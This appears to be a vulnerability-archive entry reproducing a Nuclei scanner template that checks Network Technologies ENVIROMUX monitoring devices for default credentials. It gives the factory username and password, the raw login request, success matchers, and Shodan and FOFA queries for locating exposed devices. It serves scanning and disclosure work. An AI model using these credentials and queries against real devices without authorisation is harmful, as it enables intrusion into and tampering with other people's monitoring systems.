---
title: 'enviromuux-default-login: Network Technologies Inc ENVIROMUX - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ENVIROMUX
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nti/enviromuux-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Ai-G5rTyJnZRBlEAahke2nDF3MMD8y4TcUnXTN6WLVhfu8IIoqlq6wxcDJLa09UGackYF0pwYgJtfKOhmjMzdHl89ba8SaP7NhwZPxqxl2lHEruzoR7M-5s_kc8
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nti/enviromuux-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12028
- https://pentest-tools.com/vulnerabilities-exploits/network-technologies-inc-enviromux-default-login_27103
- https://www.networktechinc.com/pdf/enviromux-using-ldap.pdf
- https://www.networktechinc.com/pdf/enviromux-xd-restore-defaults-via-rs232.pdf
- https://www.networktechinc.com/pdf/man154-scm.pdf
- https://cdn-docs.av-iq.com/instructions/man117-1.pdf
- https://www.networktechinc.com/pdf/man154.pdf
- https://www.networktechinc.com/appnotes/enviro-sems-pswd.html
- https://www.manualslib.com/manual/1832502/Nti-Enviromux-Series.html?page=38
---

# enviromuux-default-login: Network Technologies Inc ENVIROMUX - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ai-G5rTyJnZRBlEAahke2nDF3MMD8y4TcUnXTN6WLVhfu8IIoqlq6wxcDJLa09UGackYF0pwYgJtfKOhmjMzdHl89ba8SaP7NhwZPxqxl2lHEruzoR7M-5s_kc8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ENVIROMUX
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The ENVIROMUX environment monitoring system from Network Technologies Inc was found to be using its default login credentials. This default configuration could have allowed unauthorized users to gain access to the web management interface without authentication, potentially leading to information disclosure or unauthorized control over environmental monitoring systems.

## PoC

```yaml
id: enviromuux-default-login

info:
  name: Network Technologies Inc ENVIROMUX - Default Login
  author: M.Sarmad Shafiq
  severity: high
  description: |
    The ENVIROMUX environment monitoring system from Network Technologies Inc was found to be using its default login credentials. This default configuration could have allowed unauthorized users to gain access to the web management interface without authentication, potentially leading to information disclosure or unauthorized control over environmental monitoring systems.
  reference:
    - http://www.networktechinc.com/download/d-environment-monitor-16.html
    - http://www.networktechinc.com/pdf/man154.pdf
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"ENVIROMUX"
    fofa-query: body="ENVIROMUX"
  tags: default-login,networktechnologies,enviromux,vuln

variables:
  username: "root"
  password: "nti"

http:
  - raw:
      - |
        POST /goform/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"success":"true"'
          - '"cookie":"sessionId='
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206e8fca91b18eb2caa5fcc74ca566b1942e94dd6e37e4c9bb75d77985c286a695022100f5983791766a6bc5d12807d6e543d500bb3bd577397a891184745cc3d6ef2db1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_enviromuux-default-login-network-technologies-inc-enviromux-default-login.yaml`](../../pocs/2025/2025_enviromuux-default-login-network-technologies-inc-enviromux-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nti/enviromuux-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12028
- https://pentest-tools.com/vulnerabilities-exploits/network-technologies-inc-enviromux-default-login_27103
- https://www.networktechinc.com/pdf/enviromux-using-ldap.pdf
- https://www.networktechinc.com/pdf/enviromux-xd-restore-defaults-via-rs232.pdf
- https://www.networktechinc.com/pdf/man154-scm.pdf
- https://cdn-docs.av-iq.com/instructions/man117-1.pdf
- https://www.networktechinc.com/pdf/man154.pdf
- https://www.networktechinc.com/appnotes/enviro-sems-pswd.html
- https://www.manualslib.com/manual/1832502/Nti-Enviromux-Series.html?page=38
